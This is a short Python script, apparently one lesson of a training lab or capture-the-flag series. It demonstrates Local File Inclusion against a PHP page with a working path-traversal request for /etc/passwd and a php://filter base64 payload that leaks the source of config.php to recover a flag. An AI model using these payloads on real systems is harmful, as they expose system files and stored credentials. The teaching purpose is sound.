"""16 Local File Inclusion (PHP): include($page . '.php') -> read PHP source with php://filter."""
import base64
import requests
from common import PHP, step, show, find_flag, done


def get(page):
    r = requests.get(f"{PHP}/index.php", params={"page": page})
    return r.status_code, r.text


step("Normal use")
show("page=about", get("about"))
step("Traversal: try a file that does not end in .php (the suffix gets appended)")
show("page=../../../../etc/passwd", get("../../../../etc/passwd")[1][:200])
step("Including config directly EXECUTES it: PHP runs, output is empty")
show("page=config", get("config"))
step("php://filter base64-encodes the file before include, so we see the source")
code, body = get("php://filter/convert.base64-encode/resource=config")
show("raw", body)
src = base64.b64decode(body.strip()).decode()
show("decoded config.php", src)
done(find_flag(src))
